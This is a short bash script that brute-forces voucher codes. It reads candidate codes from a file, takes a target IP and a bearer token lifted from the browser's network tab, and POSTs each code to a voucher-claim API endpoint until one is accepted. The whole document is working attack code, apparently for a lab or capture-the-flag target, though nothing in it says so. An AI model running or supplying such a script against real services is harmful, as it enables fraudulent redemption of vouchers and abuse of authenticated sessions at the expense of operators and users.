#!/bin/bash

#access file of possible voucher codes
input_file="voucher_nums.txt"

#user adds IP and authorization token found in network under headers in inspect tab
read -p "Enter IP address: " IP
read -p "Enter authorization token: " authorization

while IFS= read -r code || [[ -n "$code" ]]; do
	#each line in file
	echo "$code"
		#make request to page until valid token is returned
        	curl -X POST "http://$IP/api/parents/vouchers/claim" \
  			-H "Authorization: Bearer $authorization" \
  			-H "Content-Type: application/json" \
  			-H "Accept: */*" \
  			-d "{\"code\":\"$code\"}"

        echo -e "\n"

done < "$input_file" 
